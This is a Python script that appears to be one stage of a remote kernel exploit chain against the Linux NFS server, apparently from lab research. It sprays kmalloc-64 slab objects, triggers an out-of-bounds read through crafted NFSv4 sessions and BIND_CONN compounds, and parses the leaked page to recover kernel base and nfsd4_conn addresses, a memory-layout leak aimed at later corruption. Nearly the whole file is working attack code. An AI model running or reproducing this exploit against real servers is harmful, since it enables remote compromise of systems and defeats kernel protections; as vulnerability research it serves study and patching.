#!/usr/bin/env python3
"""E2E step 1 (remote-only): place ONE extra nfsd4_conn (dedicated session D,
known socket SK) into the kmalloc-64 page at victim-page+1, then find it in
the OOB blob by its unique cn_session and solve A = base + offset.

No frees. Proves we know a controllable conn's address and its socket.
"""
import json
import os
import struct
import sys

HOST = sys.argv[1] if len(sys.argv) > 1 else "10.0.3.50"
PORT = int(sys.argv[2]) if len(sys.argv) > 2 else 2049
FIX = int(os.environ.get("S1_FIX", "2600"))
os.environ.setdefault("TF_QUIET", "1")
os.environ.setdefault("TF_KC", "0")
os.environ["SAC"] = os.environ.get("S1_SAC", "1")
os.environ["GUARD"] = os.environ.get("S1_GUARD", "1")
sys.argv = [sys.argv[0], HOST, str(PORT), "endgame"]
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, "/home/lab/nfs2root/experiments")
import tf2_endgame2 as T   # noqa: E402
import zf_exploit3 as Z    # noqa: E402
import chain2 as C2        # noqa: E402
import e1_tmpbuf as E      # noqa: E402


def solve_base(page1):
    votes = {}
    for i in range(0, len(page1) - 8, 8):
        v = struct.unpack_from("<Q", page1, i)[0]
        if 0xFFFF800000000000 <= v < 0xFFFFFF0000000000:
            off = v & 0xFFF
            if off % 0x40 == 0:
                b = v - off
                if b & 0xFFF == 0:
                    votes[b] = votes.get(b, 0) + 1
    if not votes:
        return None, 0
    b, n = max(votes.items(), key=lambda kv: kv[1])
    return b, n


def conns_in(page1):
    out = []
    for o in range(0, len(page1) - 0x40 + 1, 0x40):
        cb = struct.unpack_from("<Q", page1, o + 0x28)[0]
        xp = struct.unpack_from("<Q", page1, o + 0x10)[0]
        ses = struct.unpack_from("<Q", page1, o + 0x30)[0]
        fl = page1[o + 0x38]
        if (0xFFFFFFFFC0000000 <= cb < 0xFFFFFFFFD0000000
                and 0xFFFF800000000000 <= xp < 0xFFFFFF0000000000
                and 0xFFFF800000000000 <= ses < 0xFFFFFF0000000000
                and fl <= 3):
            out.append(dict(o=o, xp=xp, ses=ses, cb=cb, flags=fl,
                            nx=struct.unpack_from("<Q", page1, o + 0x18)[0],
                            pr=struct.unpack_from("<Q", page1, o + 0x20)[0],
                            pers=struct.unpack_from("<Q", page1, o)[0]))
    return out


def main():
    ch = T._new_chain()
    # dedicated 42-slot session FIRST: keeps kmalloc-96 page-aligned and its
    # conn exists before the victim page (so it cannot be in page+1)
    sid_d, cached, reqs = ch.cn.create_session(Z.MAXRESP_CACHED, 42, "ded")
    print("[s1] ded sid=%s cached=%d reqs=%d" %
          (sid_d.hex()[:12], cached, reqs), flush=True)
    ch.fill96(why="s1")
    _s, made = E.spray_names(ch, FIX, tag=0x53310000, sock=ch.cn)
    print("[s1] fix64 %d free64=%s" % (made, E.slab_free("kmalloc-64")),
          flush=True)
    sid = T.build_victim(ch, None, index=96)
    off, _b, info = T.wire_map(ch, sid)
    if not off:
        print("[s1] no wire map %r" % (info,), flush=True)
        return 1
    ch.map_offsets(sid, off)
    idx = {o: i for i, o in off.items()}
    w, t = idx.get(0xF00), idx.get(0xF60)
    if w is None or t is None:
        print("[s1] no 0xF00/0xF60", flush=True)
        return 1
    ch.arm_candidate(sid, w)
    # one extra conn on a fresh socket, bound to the dedicated session
    sk = Z.Transport(HOST, PORT, ch.stats, "s1bind")
    st, body, _f = sk.call(Z.compound(b"", [Z.p32(Z.OP_BIND_CONN) + sid_d
                                            + Z.p32(1) + Z.p32(0)]),
                           label="s1bind")
    st2, ops = Z.walk(body)
    print("[s1] bind st=%s op=%s" %
          (Z.status_name(st), None if not ops else ops[0][1]), flush=True)
    blob, full = T.replay_window(ch, sid, t, label="s1win")
    page1 = blob[0x1000 - (0xF60 + 0x47):]
    base, votes = solve_base(page1)
    cs = conns_in(page1)
    from collections import Counter
    ses_cnt = Counter(c["ses"] for c in cs)
    print("[s1] page1 len=%d conns=%d base=%s votes=%d ses_groups=%s" %
          (len(page1), len(cs), None if base is None else hex(base), votes,
           [(hex(s), n) for s, n in ses_cnt.most_common(4)]), flush=True)
    if base is not None:
        singles = [c for c in cs if ses_cnt[c["ses"]] == 1]
        for c in singles:
            print("[s1] SINGLE o=%#x A=%#x ses=%#x xp=%#x cb=%#x" %
                  (c["o"], base + c["o"] + 0x1000 * 0, c["ses"], c["xp"],
                   c["cb"]), flush=True)
        # page+1 base is the leak base; A = base + offset
        for c in singles:
            print("[s1] SINGLE-off A=%#x off=%#x" %
                  (base + c["o"], c["o"]), flush=True)
    T.rec("s1", base=None if base is None else hex(base), votes=votes,
          nconns=len(cs), groups=[(hex(s), n) for s, n in ses_cnt.most_common(3)])
    try:
        T.store_sweep(ch, sid, w, Z.build_disarm(), "disarm", 1)
    except Exception:                                    # noqa: BLE001
        pass
    T._drop_chain(ch)
    return 0


if __name__ == "__main__":
    sys.exit(main())
